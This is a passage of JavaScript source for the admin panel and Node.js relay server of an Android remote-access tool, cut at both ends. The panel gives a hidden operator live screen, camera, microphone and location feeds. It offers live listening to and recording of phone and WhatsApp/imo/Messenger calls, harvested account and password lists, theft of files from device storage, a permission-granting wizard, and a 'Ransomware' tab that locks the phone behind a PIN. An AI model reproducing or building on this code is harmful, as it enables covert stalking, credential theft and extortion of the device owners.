 scrCv=el('scrCv');
 cmd('screen_start');streams.screen=true;
 var cv=scrCv,down=false,sx=0,sy=0,st=0,moved=false;
 function norm(e){
  var r=cv.getBoundingClientRect(),dpr=window.devicePixelRatio||1;
  var cx=(e.clientX-r.left)*dpr,cy=(e.clientY-r.top)*dpr;
  var f=cv._fit||{x:0,y:0,w:cv.width||1,h:cv.height||1};
  return {x:Math.max(0,Math.min(1,(cx-f.x)/f.w)),y:Math.max(0,Math.min(1,(cy-f.y)/f.h))};
 }
 cv.onpointerdown=function(e){e.preventDefault();down=true;moved=false;
  var p=norm(e);sx=p.x;sy=p.y;st=Date.now();try{cv.setPointerCapture(e.pointerId)}catch(x){}};
 cv.onpointermove=function(e){if(!down)return;var p=norm(e);
  if(Math.abs(p.x-sx)>.02||Math.abs(p.y-sy)>.02)moved=true;};
 cv.onpointerup=function(e){if(!down)return;down=false;var p=norm(e),dt=Date.now()-st;
  if(!moved||dt<120)cmd('screen_tap',{x:p.x,y:p.y});
  else cmd('screen_swipe',{x1:sx,y1:sy,x2:p.x,y2:p.y,ms:Math.min(600,Math.max(120,dt))});};
 var ks=b.querySelectorAll('[data-k]');
 for(var i=0;i<ks.length;i++)ks[i].onclick=function(){cmd('screen_key',{k:this.getAttribute('data-k')})};
 el('ssend').onclick=function(){var v=el('stx').value;if(v){cmd('screen_text',{text:v});el('stx').value='';}};
 el('stx').onkeydown=function(e){if(e.key==='Enter')el('ssend').click()};
 el('ssnd').onclick=function(){audioInit();
  if(streams.snd){cmd('snd_stop');streams.snd=false;this.classList.remove('on');}
  else{cmd('snd_start');streams.snd=true;this.classList.add('on');}};
 el('srec').onclick=function(){startRec('screen',cv)};
 el('sstop').onclick=function(){stopRec();cmd('screen_stop');streams.screen=false;};
}

/* ---------- camera ---------- */
function cam(b){
 setTxt('ttl','Live Camera');curView='cam';
 b.innerHTML='<div class="stage"><canvas id="camCv"></canvas></div>'+
 '<div class="toolbar"><button class="btn" id="cf">Front</button>'+
 '<button class="btn" id="cb">Back</button><button class="btn" id="cm">Audio</button>'+
 '<button class="btn" id="cr">● Record</button><button class="btn ghost" id="cs">Stop</button></div>';
 camCv=el('camCv');
 cmd('cam_start',{front:true});streams.cam=true;
 el('cf').onclick=function(){cmd('cam_flip',{front:true})};
 el('cb').onclick=function(){cmd('cam_flip',{front:false})};
 el('cm').onclick=function(){audioInit();
  if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
  else{cmd('mic_start');streams.mic=true;this.classList.add('on');}};
 el('cr').onclick=function(){startRec('cam',camCv)};
 el('cs').onclick=function(){stopRec();cmd('cam_stop');streams.cam=false;};
}

/* ---------- mic ---------- */
function mic(b){
 setTxt('ttl','Microphone');curView='mic';
 b.innerHTML='<div class="stage" style="height:120px"><div class="dim" style="margin:auto">microphone</div></div>'+
 '<div class="toolbar"><button class="btn" id="ml">Live</button>'+
 '<button class="btn" id="mr">● Record</button><button class="btn ghost" id="ms">Stop</button></div>';
 el('ml').onclick=function(){audioInit();
  if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
  else{cmd('mic_start');streams.mic=true;this.classList.add('on');}};
 el('mr').onclick=function(){audioInit();startRec('mic',null)};
 el('ms').onclick=function(){stopRec();cmd('mic_stop');streams.mic=false;};
}

/* ---------- location ---------- */
function loc(b){
 setTxt('ttl','Location');curView='loc';
 b.innerHTML='<div id="map"><span class="dim">map loading…</span></div>'+
 '<div class="toolbar"><button class="btn primary" id="lon">Start live</button>'+
 '<button class="btn ghost" id="loff">Stop</button><button class="btn" id="lone">Refresh</button>'+
 '<button class="btn" id="lmap">Google Maps</button></div>'+
 '<div class="out" id="linfo">waiting…</div>';
 mapReady=false;map=null;marker=null;
 needLeaflet(function(ok){
  var box=el('map');if(!box)return;
  if(ok&&typeof L!=='undefined'){
   try{box.innerHTML='';map=L.map('map').setView([23.8103,90.4125],12);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png',{maxZoom:19}).addTo(map);
    mapReady=true;}
   catch(e){box.innerHTML='<iframe id="osmfr"></iframe>';mapReady=false;}
  }else{box.innerHTML='<iframe id="osmfr"></iframe>';mapReady=false;}
 });
 el('lon').onclick=function(){cmd('loc_start');toast('live location on')};
 el('loff').onclick=function(){cmd('loc_stop');toast('off')};
 el('lone').onclick=function(){cmd('loc_once');toast('requested')};
 el('lmap').onclick=function(){if(!lastLoc)return toast('no position yet');
  window.open('https://maps.google.com/?q='+lastLoc.lat+','+lastLoc.lon,'_blank')};
 cmd('loc_once');
}

function onLoc(m){
 lastLoc={lat:m.lat,lon:m.lon};
 var info=el('linfo');
 if(info)info.textContent='Lat: '+m.lat+'\nLon: '+m.lon+'\nAcc: '+m.acc+' m\nSpeed: '+
  ((m.speed||m.spd||0)).toFixed(1)+' km/h\nProvider: '+(m.prv||'-')+'\nTime: '+new Date(m.t).toLocaleString();
 if(mapReady&&map&&typeof L!=='undefined'){
  try{if(!marker)marker=L.marker([m.lat,m.lon]).addTo(map);else marker.setLatLng([m.lat,m.lon]);
   map.setView([m.lat,m.lon],17);}catch(e){}
  return;
 }
 var fr=el('osmfr');
 if(fr){var d=0.004;
  fr.src='https://www.openstreetmap.org/export/embed.html?bbox='+(m.lon-d)+','+(m.lat-d)+','+
   (m.lon+d)+','+(m.lat+d)+'&layer=mapnik&marker='+m.lat+','+m.lon;}
}

function onCall(m){
 var e=el('callstate');if(e)e.textContent=(m.state||'')+(m.num?' · '+m.num:'');
}

/* ---------- gallery ---------- */
function gal(b){
 setTxt('ttl','Gallery');curView='gal';
 b.innerHTML='<div class="bk" id="gkb"></div>'+
 '<div class="toolbar"><button class="btn" id="gmore">Load more</button>'+
 '<button class="btn" id="gref">⟳</button></div><div class="gal" id="gg"></div>';
 galPage=0;galBucket='';
 el('gmore').onclick=function(){galPage++;loadGal()};
 el('gref').onclick=function(){galPage=0;loadGal()};
 cmd('gallery_buckets').then(function(r){
  var kb=el('gkb');if(!kb)return;kb.innerHTML='';
  var all=document.createElement('div');all.textContent='All';all.className='act';
  all.onclick=function(){galBucket='';galPage=0;
   var cs=document.querySelectorAll('#gkb div');
   for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
   all.classList.add('act');loadGal();};
  kb.appendChild(all);
  ((r&&r.items)||[]).forEach(function(it){
   var d=document.createElement('div');d.textContent=it.n;
   d.onclick=function(){galBucket=it.id;galPage=0;
    var cs=document.querySelectorAll('#gkb div');
    for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
    d.classList.add('act');loadGal();};
   kb.appendChild(d);});
 });
 loadGal();
}

function loadGal(){
 cmd('gallery_list',{bucket:galBucket,page:galPage},40000).then(function(r){
  var g=el('gg');if(!g)return;
  if(galPage===0)g.innerHTML='';
  var items=(r&&r.items)||[];
  if(!items.length){if(galPage===0)g.innerHTML='<p class="dim">empty</p>';return;}
  items.forEach(function(it){
   var c=document.createElement('div');c.className='gt';
   var im=document.createElement('img');im.loading='lazy';im.src=dlUrl(it,true);
   c.appendChild(im);
   if(it.v){var v=document.createElement('div');v.className='v';v.textContent='▶';c.appendChild(v);}
   c.onclick=function(){preview({n:it.n,p:it.p,v:it.v,a:false,i:!it.v})};
   g.appendChild(c);
  });
 });
}

/* ---------- calls ---------- */
function callTab(b){
 setTxt('ttl','Calls');curView='call';
 b.innerHTML='<div class="rowbtns">'+
 '<button class="btn" id="clive">☎️ Live listen</button>'+
 '<button class="btn" id="cauto">Auto live</button>'+
 '<button class="btn" id="crec">Record on</button>'+
 '<button class="btn" id="crecoff">off</button>'+
 '<button class="btn danger" id="cclear">Clear all</button></div>'+
 '<div class="dim" id="callstate" style="margin-top:8px"></div><div class="list" id="clist"></div>';
 el('clive').onclick=function(){audioInit();
  if(streams.call){cmd('call_live_off');streams.call=false;this.classList.remove('on');}
  else{cmd('call_live_on');streams.call=true;this.classList.add('on');toast('live call audio');}};
 el('cauto').onclick=function(){
  if(this.classList.contains('on')){cmd('call_auto_off');this.classList.remove('on');toast('auto off');}
  else{cmd('call_auto_on');this.classList.add('on');toast('auto on');}};
 el('crec').onclick=function(){cmd('call_rec_on');toast('on')};
 el('crecoff').onclick=function(){cmd('call_rec_off');toast('off')};
 el('cclear').onclick=function(){if(!confirm('Delete all call records?'))return;
  cmd('call_clear').then(function(){toast('cleared');open('call')});};
 cmd('call_list').then(function(r){
  var box=el('clist');if(!box)return;box.innerHTML='';
  var items=(r&&r.items)||[];
  if(!items.length){box.innerHTML='<div class="item"><div class="nm dim">no record</div></div>';return;}
  items.slice().reverse().forEach(function(it){
   var row=document.createElement('div');row.className='item';
   row.innerHTML='<div class="ic">🎙</div><div class="nm"></div><div class="sz">'+fmt(it.s)+'</div>';
   row.querySelector('.nm').textContent=it.n;
   row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
   box.appendChild(row);});
 });
}

/* ---------- app calls ---------- */
function voipTab(b){
 setTxt('ttl','App calls');curView='voip';
 b.innerHTML='<p class="dim">শুধু অডিও — স্ক্রিন মিরর হয় না। WhatsApp / imo / Messenger সব ক্যাপচার হয়।</p>'+
 '<div class="rowbtns"><button class="btn primary" id="vauto">Auto record</button>'+
 '<button class="btn" id="von">🎧 Live listen</button><button class="btn" id="vmode">Mic only</button>'+
 '<button class="btn" id="voff">Stop</button>'+
 '<button class="btn danger" id="vclear">🗑 Clear</button></div>'+
 '<div class="dim" id="vstate" style="margin-top:8px"></div><div class="list" id="vlist"></div>';
 el('vauto').onclick=function(){
  if(this.classList.contains('on')){cmd('voip_auto_off');this.classList.remove('on');toast('auto off');}
  else{cmd('voip_auto_on');this.classList.add('on');toast('auto on');}};
 el('von').onclick=function(){audioInit();var btn=this;
  cmd('voip_start').then(function(r){
   if(r&&r.ok){streams.voip=true;btn.classList.add('on');toast('live');}
   else toast('কনসেন্ট দিন — ফোনে ডায়ালগ আসছে');});};
 el('vmode').onclick=function(){var btn=this;
  cmd('voip_mode_toggle').then(function(r){var on=!!(r&&r.mic_only);
   btn.classList.toggle('on',on);toast(on?'mic-only':'playback');});};
 el('voff').onclick=function(){cmd('voip_stop');streams.voip=false;
  el('von').classList.remove('on');toast('stopped');};
 el('vclear').onclick=function(){if(!confirm('সব app call record মুছবে?'))return;
  cmd('voip_clear',{},40000).then(function(r){toast('deleted '+((r&&r.n)||0));open('voip')});};
 loadVoip();
}

function loadVoip(){
 cmd('voip_list').then(function(r){
  var box=el('vlist');if(!box)return;box.innerHTML='';
  var st=el('vstate');if(st)st.textContent=(r&&r.on)?'● capturing now':'idle';
  var mb=el('vmode');if(mb&&r)mb.classList.toggle('on',!!r.mic_only);
  var items=(r&&r.items)||[];
  if(!items.length){box.innerHTML='<div class="item"><div class="nm dim">no record</div></div>';return;}
  items.slice().reverse().forEach(function(it){
   var row=document.createElement('div');row.className='item';
   row.innerHTML='<div class="ic">📱</div><div class="nm"></div><div class="sz">'+fmt(it.s)+'</div>';
   row.querySelector('.nm').textContent=it.n;
   row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
   box.appendChild(row);});
 });
}

/* ---------- accounts ---------- */
function acct(b){
 setTxt('ttl','Accounts');curView='acct';
 b.innerHTML='<div class="toolbar"><button class="btn primary" id="alo">Load</button>'+
 '<button class="btn" id="adl">⬇ .txt</button></div><pre class="out" id="ao">tap Load</pre>';
 function load(){setTxt('ao','loading…');
  cmd('accounts',{},40000).then(function(r){setTxt('ao',(r&&r.text)||(r&&r.err)||'empty')});}
 el('alo').onclick=load;
 el('adl').onclick=function(){cmd('accounts',{},40000).then(function(r){
  dlText('accounts_'+Date.now()+'.txt',(r&&r.text)||'')});};
 load();
}

/* ---------- ransom ---------- */
function ransom(b){
 setTxt('ttl','Ransomware');curView='ransom';
 b.innerHTML='<div class="cards"><div class="kv"><b>Current PIN</b><div id="rp">…</div></div></div>'+
 '<div class="toolbar"><input id="rpin" placeholder="new pin (3-12 digits)">'+
 '<button class="btn primary" id="rsave">Change PIN</button></div>'+
 '<div class="rowbtns"><button class="btn" id="rlock">🔒 Lock</button>'+
 '<button class="btn" id="runlock">🔓 Unlock</button>'+
 '<button class="btn" id="rtxt">✏️ Change message</button></div>';
 cmd('ransom_pass_get').then(function(r){setTxt('rp',(r&&r.pass)||'-')});
 el('rsave').onclick=function(){
  var v=el('rpin').value.trim();if(!v)return toast('pin দাও');
  cmd('ransom_pass_set',{pass:v}).then(function(r){
   if(r&&r.ok){toast('PIN changed');setTxt('rp',r.pass);el('rpin').value='';}
   else toast('failed');});};
 el('rlock').onclick=function(){cmd('lock');toast('locked')};
 el('runlock').onclick=function(){cmd('unlock');toast('unlocked')};
 el('rtxt').onclick=function(){ask('Lock message',function(v){cmd('lock');toast('sent')})};
}

/* ---------- helpers ---------- */
function b64(s){return btoa(unescape(encodeURIComponent(s)))
 .replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');}
function fmt(n){if(n<1024)return n+' B';if(n<1048576)return (n/1024|0)+' KB';
 if(n<1073741824)return (n/1048576).toFixed(1)+' MB';return (n/1073741824).toFixed(2)+' GB';}
function esc(s){return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;')
 .replace(/>/g,'&gt;').replace(/"/g,'&quot;');}

var QUICK=[['🏠 Internal','/sdcard'],['⬇ Download','/sdcard/Download'],
 ['📷 DCIM','/sdcard/DCIM'],['🖼 Pictures','/sdcard/Pictures'],['🎬 Movies','/sdcard/Movies'],
 ['🎵 Music','/sdcard/Music'],['📄 Documents','/sdcard/Documents'],
 ['💬 WhatsApp','/sdcard/WhatsApp/Media'],['🤖 Android','/sdcard/Android/data']];

/* ---------- files ---------- */
function files(b){
 setTxt('ttl','Files');curView='files';
 b.innerHTML='<div class="toolbar"><button class="btn" id="fup">⬆</button>'+
 '<div id="fpath" class="path">/</div><button class="btn" id="fmk">＋</button>'+
 '<label class="btn" for="fin">📤</label><button class="btn" id="ftr">🗑</button>'+
 '<input id="fin" type="file" multiple hidden></div>'+
 '<div class="bk" id="fquick"></div><div id="flist" class="list"></div>';
 el('fup').onclick=function(){if(upPath)loadDir(upPath)};
 el('ftr').onclick=function(){open('trash')};
 el('fmk').onclick=function(){ask('Folder name',function(v){
  cmd('file_mkdir',{path:curEnc,name:v}).then(function(){loadDir(curEnc)})})};
 el('fin').onchange=function(e){upload([].slice.call(e.target.files),curEnc);e.target.value=''};
 buildQuick(el('fquick'),loadDir);
 loadDir('');
}

function buildQuick(box,go){
 if(!box)return;box.innerHTML='';
 QUICK.forEach(function(q){var d=document.createElement('div');
  d.textContent=q[0];d.onclick=function(){go(b64(q[1]))};box.appendChild(d);});
}

function loadDir(p){
 cmd('file_list',{path:p}).then(function(r){
  if(!r||!r.ok)return toast('cannot open');
  curEnc=r.p||'';curPath=r.path||'';upPath=r.up||'';
  setTxt('fpath',curPath);
  var box=el('flist');if(!box)return;box.innerHTML='';
  if(!r.items||!r.items.length){box.innerHTML='<div class="item"><div class="nm dim">empty</div></div>';return;}
  r.items.forEach(function(it){
   var row=document.createElement('div');row.className='item';
   var ic=document.createElement('div');ic.className='ic';
   ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
   var nm=document.createElement('div');nm.className='nm';nm.textContent=it.n;
   var sz=document.createElement('div');sz.className='sz';sz.textContent=it.d?'':fmt(it.s);
   var go=document.createElement('div');go.className='go';go.textContent=it.d?'›':'⋮';
   row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);row.appendChild(go);
   row.onclick=function(){if(it.d)loadDir(it.p);else fileMenu(it)};
   box.appendChild(row);});
 });
}
function redraw(){loadDir(curEnc)}

/* ---------- trash ---------- */
function trash(b){
 setTxt('ttl','Trash');curView='trash';
 b.innerHTML='<div class="toolbar"><button class="btn danger" id="tempty">Empty trash</button>'+
 '<button class="btn" id="tref">⟳</button><label class="btn" for="tin">📤</label>'+
 '<input id="tin" type="file" multiple hidden></div>'+
 '<p class="dim" style="margin-top:8px">tap to open · ↩ restore</p><div class="list" id="tlist"></div>';
 el('tempty').onclick=function(){if(!confirm('Delete everything in trash?'))return;
  cmd('trash_empty').then(function(){toast('emptied');loadTrash()})};
 el('tref').onclick=loadTrash;
 el('tin').onchange=function(e){var fs=[].slice.call(e.target.files);e.target.value='';
  if(!fs.length)return;
  cmd('trash_list').then(function(r){if(r&&r.p)upload(fs,r.p,function(){loadTrash()})});};
 loadTrash();
}

function loadTrash(){
 cmd('trash_list').then(function(r){
  var box=el('tlist');if(!box)return;box.innerHTML='';
  var items=(r&&r.items)||[];
  if(!items.length){box.innerHTML='<div class="item"><div class="nm dim">trash is empty</div></div>';return;}
  items.forEach(function(it){
   var row=document.createElement('div');row.className='item';
   var ic=document.createElement('div');ic.className='ic';
   ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
   var nm=document.createElement('div');nm.className='nm';nm.textContent=it.n;
   var back=document.createElement('div');back.className='go';back.textContent='↩';
   back.onclick=function(e){e.stopPropagation();
    cmd('trash_restore',{id:it.id}).then(function(x){toast(x&&x.ok?'restored':'failed');loadTrash()})};
   var del=document.createElement('div');del.className='sz';del.textContent='✕';
   del.onclick=function(e){e.stopPropagation();
    cmd('trash_delete',{id:it.id}).then(function(){toast('deleted');loadTrash()})};
   row.appendChild(ic);row.appendChild(nm);row.appendChild(back);row.appendChild(del);
   row.onclick=function(){if(it.d)return toast('folder');
    preview({n:it.n,p:it.p,v:it.v,a:it.a,i:it.i})};
   box.appendChild(row);});
 });
}

/* ---------- file menu ---------- */
function fileMenu(it){
 var items=[];
 if(it.d)items.push({label:'📂 Open folder',fn:function(){loadDir(it.p)}});
 if(it.i||it.v||it.a)items.push({label:'👁 Open',fn:function(){preview(it)}});
 items.push({label:'⬇ Download',fn:function(){download(it)}});
 if(it.d)items.push({label:'🗜 ZIP',fn:function(){toast('zipping…');
  cmd('file_zip',{path:it.p},120000).then(function(r){
   if(!r||!r.ok)return toast('failed');location.href=dlUrl({n:r.name,p:r.path},false);})}});
 items.push({label:'ℹ Properties',fn:function(){
  showModal('<pre style="font-size:12px;white-space:pre-wrap;max-width:90vw">'+
   esc('Name: '+it.n+'\nPath: '+(curPath||'')+'\nType: '+(it.d?'Folder':'File')+
   '\nSize: '+(it.d?'-':fmt(it.s)))+'</pre>')}});
 items.push({label:'✏ Rename',fn:function(){ask('New name',function(v){
  cmd('file_rename',{path:it.p,name:v}).then(redraw)})}});
 items.push({label:'📋 Copy to…',fn:function(){pickDir('Copy to…',function(dest){
  cmd('file_copy',{path:it.p,dest:b64(dest)}).then(function(r){
   toast(r&&r.ok?'copied':'failed');redraw()})})}});
 items.push({label:'✂ Move to…',fn:function(){pickDir('Move to…',function(dest){
  cmd('file_move',{path:it.p,dest:b64(dest)}).then(function(r){
   toast(r&&r.ok?'moved':'failed');redraw()})})}});
 items.push({label:'🗜 Zip here',fn:function(){
  cmd('file_zip',{path:it.p},120000).then(function(r){
   toast(r&&r.ok?'zipped':'failed');redraw()})}});
 items.push({label:'🗑 Move to Trash',fn:function(){
  cmd('file_delete',{path:it.p}).then(function(r){
   toast(r&&r.ok?'moved to trash':'failed');redraw()})}});
 items.push({label:'❌ Delete permanently',red:true,fn:function(){
  if(!confirm('Delete '+(it.d?'folder ':'')+it.n+' permanently?'))return;
  cmd('file_delete_perm',{path:it.p}).then(function(r){
   toast(r&&r.ok?'deleted':'failed');redraw()})}});
 sheet(it.n,items);
}

/* ---------- picker ---------- */
function pickDir(title,cb){
 pickCb=cb;setTxt('pttl',title||'Choose folder');
 var p=el('picker');if(p)p.classList.add('on');
 buildQuick(el('pquick'),pickLoad);pickLoad('');
}
function pickLoad(p){
 cmd('file_list',{path:p}).then(function(r){
  if(!r||!r.ok)return toast('cannot open');
  pickEnc=r.p||'';pickPath=r.path||'';pickUp=r.up||'';
  setTxt('ppath',pickPath);
  var box=el('plist');if(!box)return;box.innerHTML='';
  var items=(r.items||[]).filter(function(x){return x.d});
  if(!items.length){box.innerHTML='<div class="item"><div class="nm dim">no sub-folder</div></div>';return;}
  items.forEach(function(it){
   var row=document.createElement('div');row.className='item';
   row.innerHTML='<div class="ic">📁</div><div class="nm"></div><div class="go">›</div>';
   row.querySelector('.nm').textContent=it.n;
   row.onclick=function(){pickLoad(it.p)};box.appendChild(row);});
 });
}

function dlUrl(it,inline){
 var q=localStorage.getItem('phcpw_token')||'';
 return '/api/dl?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(it.p)+
  '&name='+encodeURIComponent(it.n)+(inline?'&inline=1':'')+(q?'&token='+encodeURIComponent(q):'');
}
function download(it){
 var a=document.createElement('a');a.href=dlUrl(it,false);a.download=it.n;a.click();toast('downloading');
}

function closeView(){
 var v=el('viewer');if(v)v.classList.remove('on');
 var b=el('vbody');if(b)b.innerHTML='';
 if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
}
function preview(it){
 curItem=it;var v=el('viewer');if(v)v.classList.add('on');
 setTxt('vttl',it.n);
 var body=el('vbody');if(!body)return;body.innerHTML='';
 if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
 var u=dlUrl(it,true),e;
 if(it.v){e=document.createElement('video');e.controls=true;e.autoplay=true;e.playsInline=true;}
 else if(it.a){e=document.createElement('audio');e.controls=true;e.autoplay=true;}
 else if(it.i){e=document.createElement('img');}
 else{body.innerHTML='<span class="dim">no preview</span>';return;}
 e.src=u;e.style.maxWidth='100%';e.style.maxHeight='100%';
 e.onerror=function(){body.innerHTML='<span class="dim">failed</span>'};
 body.appendChild(e);
}

function upload(list,pathEnc,done){
 var i=0;
 function next(){
  if(i>=list.length){toast('upload done');if(done)return done();return redraw();}
  var f=list[i++];toast('uploading '+f.name);
  var q=localStorage.getItem('phcpw_token')||'';
  fetch('/api/up?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(pathEnc)+
   '&name='+encodeURIComponent(f.name)+(q?'&token='+encodeURIComponent(q):''),
   {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
   .catch(function(){toast('failed '+f.name)}).then(next);
 }
 next();
}

function txt(kind){
 setTxt('ttl',kind);curView=kind;
 var b=el('body');if(!b)return;
 b.innerHTML='<div class="toolbar"><input id="tf" placeholder="filter">'+
 '<button class="btn" id="tr">⟳</button></div><pre id="to" class="out"></pre>';
 el('tr').onclick=function(){txt(kind)};
 cmd(kind).then(function(r){setTxt('to',(r&&r.text)||(r&&r.err)||'empty')});
}

function vault(b){
 setTxt('ttl','Passwords');curView='vault';
 b.innerHTML='<div class="toolbar"><button class="btn" id="vl">Load</button>'+
 '<button class="btn danger" id="vc">Clear</button><input id="vf" placeholder="filter"></div>'+
 '<div id="vo" class="vault"></div>';
 el('vl').onclick=function(){open('vault')};
 el('vc').onclick=function(){if(!confirm('Clear all?'))return;
  cmd('vault_clear').then(function(){toast('cleared');open('vault')})};
 cmd('vault').then(function(r){
  var box=el('vo');if(!box)return;box.innerHTML='';
  if(!r||!r.text||!r.text.trim()){box.innerHTML='<p class="dim">empty</p>';return;}
  r.text.split('=====================================').forEach(function(s){
   if(!s.trim())return;var c=document.createElement('div');c.className='vcard';
   c.textContent=s.trim();box.appendChild(c);});
  el('vf').oninput=function(){var q=this.value.toLowerCase();
   var cs=box.querySelectorAll('.vcard');
   for(var i=0;i<cs.length;i++)cs[i].style.display=
    cs[i].textContent.toLowerCase().indexOf(q)>=0?'':'none';};
 });
}

function perms(b){
 setTxt('ttl','Permissions');curView='perms';
 b.innerHTML='<div class="toolbar"><button class="btn" id="pr">⟳</button>'+
 '<button class="btn primary" id="pa">Grant all</button></div><div id="pl" class="list"></div>';
 el('pr').onclick=function(){open('perms')};
 el('pa').onclick=function(){cmd('perm_wizard');toast('wizard opened');setTimeout(function(){open('perms')},2500)};
 cmd('perm_list').then(function(r){
  var box=el('pl');if(!box)return;box.innerHTML='';
  ((r&&r.items)||[]).forEach(function(it){
   var row=document.createElement('div');row.className='item';
   var ic=document.createElement('div');ic.className='ic';ic.textContent=it.ok?'✅':'❌';
   var nm=document.createElement('div');nm.className='nm';nm.textContent=it.name;
   row.appendChild(ic);row.appendChild(nm);
   if(!it.ok){var btn=document.createElement('button');btn.className='btn';btn.textContent='Request';
    btn.onclick=function(e){e.stopPropagation();cmd('perm_request',{perm:it.perm});
     toast('sent — ফোনে ডায়ালগ');setTimeout(function(){open('perms')},4000);};
    row.appendChild(btn);}
   box.appendChild(row);});
 });
}

function wire(){
 el('mok').onclick=function(){var v=el('mi').value.trim(),cb=askCb;closeModal();if(cb&&v)cb(v)};
 el('mno').onclick=closeModal;
 el('mi').onkeydown=function(e){if(e.key==='Enter')el('mok').click()};
 el('vclose').onclick=closeView;
 el('vdl').onclick=function(){if(curItem)download(curItem)};
 el('back').onclick=function(){if(curView&&curView!=='overview')open('overview');else goBack();};
 el('sclose').onclick=closeSheet;
 el('sheet').onclick=function(e){if(e.target.id==='sheet')closeSheet()};
 el('pup').onclick=function(){if(pickUp)pickLoad(pickUp)};
 el('pmk').onclick=function(){ask('Folder name',function(v){
  cmd('file_mkdir',{path:pickEnc,name:v}).then(function(){pickLoad(pickEnc)})})};
 el('pok').onclick=function(){var cb=pickCb,c=pickPath;pickCb=null;
  var p=el('picker');if(p)p.classList.remove('on');if(cb&&c)cb(c);};
 el('pclose').onclick=function(){pickCb=null;var p=el('picker');if(p)p.classList.remove('on')};
 el('wallFile').onchange=function(e){
  var f=e.target.files[0];if(!f)return;toast('setting wallpaper…');
  var q=localStorage.getItem('phcpw_token')||'';
  fetch('/api/wall?id='+encodeURIComponent(cur)+'&dir='+encodeURIComponent(b64('/sdcard'))+
   (q?'&token='+encodeURIComponent(q):''),
   {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
   .then(function(r){return r.json()})
   .then(function(d){toast(d&&d.ok?'wallpaper set':'failed')})
   .catch(function(){toast('failed')});
  e.target.value='';};
 window.addEventListener('pagehide',flushStops);
 window.addEventListener('beforeunload',flushStops);
 document.addEventListener('visibilitychange',function(){
  if(document.visibilityState==='visible'&&(!ws||ws.readyState>1))connect();});
 setInterval(function(){
  if(!cur||!ws||ws.readyState!==1)return;
  if(streams.screen)rawCmd('screen_ping');
  if(streams.cam)rawCmd('cam_ping');
  if(streams.mic)rawCmd('mic_ping');
  if(streams.snd)rawCmd('snd_ping');
 },3000);
}

wire();
window.__appReady=true;
connect();
})();`;

/* ---------------- helpers ---------------- */
function frame(type, tid, payload) {
  const b = Buffer.allocUnsafe(5 + payload.length);
  b[0] = type.charCodeAt(0);
  b.writeUInt32BE(tid >>> 0, 1);
  payload.copy(b, 5);
  return b;
}

function deviceList() {
  return [...devices.values()].map(d => ({
    id: d.id, info: d.info, online: d.online, lastSeen: d.lastSeen
  })).sort((a, b) => b.lastSeen - a.lastSeen);
}

function pushDevices() {
  const msg = JSON.stringify({ type: 'devices', list: deviceList() });
  for (const a of admins) { if (alive(a) && a.bufferedAmount < HIGH) try { a.send(msg); } catch (_) {} }
}
function pushStatus(id, online) {
  const msg = JSON.stringify({ type: 'status', id, online });
  for (const a of admins) { if (alive(a) && a.bufferedAmount < HIGH) try { a.send(msg); } catch (_) {} }
}

function json(res, code, obj) {
  try {
    if (res.writableEnded) return;
    res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
    res.end(JSON.stringify(obj));
  } catch (_) {}
}

/* streaming upload with backpressure + early chunk buffering is device-side */
function streamUp(d, tid, req, arm, done) {
  let pending = null, ended = false, finished = false, scheduled = false;
  const finish = ok => { if (!finished) { finished = true; done(ok); } };
  const flush = () => {
    if (finished) return;
    if (!alive(d.ws)) return finish(false);
    while (pending && pending.length) {
      if (d.ws.bufferedAmount > HIGH) {
        if (!scheduled) { scheduled = true; setTimeout(() => { scheduled = false; flush(); }, 12); }
        return;
      }
      const take = Math.min(32768, pending.length);
      const chunk = pending.subarray(0, take);
      pending = pending.length > take ? pending.subarray(take) : null;
      try { d.ws.send(frame('U', tid, chunk)); } catch (_) { return finish(false); }
    }
    if (ended) finish(true);
  };
  req.on('data', c => { arm(); pending = pending ? Buffer.concat([pending, c]) : c; flush(); });
  req.on('end', () => { ended = true; flush(); });
  req.on('aborted', () => finish(false));
  req.on('error', () => finish(false));
}

/* ---------------- HTTP ---------------- */
const server = http.createServer((req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;

  if (path === '/healthz' || path === '/api/ping') {
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
    return res.end('ok');
  }
  if (path === '/') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(PAGE.replace('<!--APPJS-->', () => APPJS));
  }
  if (path === '/app.js') {
    res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(APPJS);
  }

  if (!authOk(url, req)) return json(res, 401, { err: 'auth' });

  if (path === '/api/devices') return json(res, 200, { list: deviceList() });

  if (path === '/api/dl') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });
    const tid = nextTid(), cid = nextCid();
    const name = safeName(url.searchParams.get('name') || 'file.bin');
    const inline = url.searchParams.get('inline') === '1';
    const rng = parseRange(req.headers.range);
    const t = { res, kind: 'dl', name, mime: mimeOf(name), inline, rng, started: false, timer: null, deviceId: d.id };
    transfers.set(tid, t);
    t.timer = setTimeout(() => {
      if (t.started) return;
      transfers.delete(tid);
      try { json(res, 504, { err: 'device timeout' }); } catch (_) {}
    }, 20000);
    try {
      d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_get', tid,
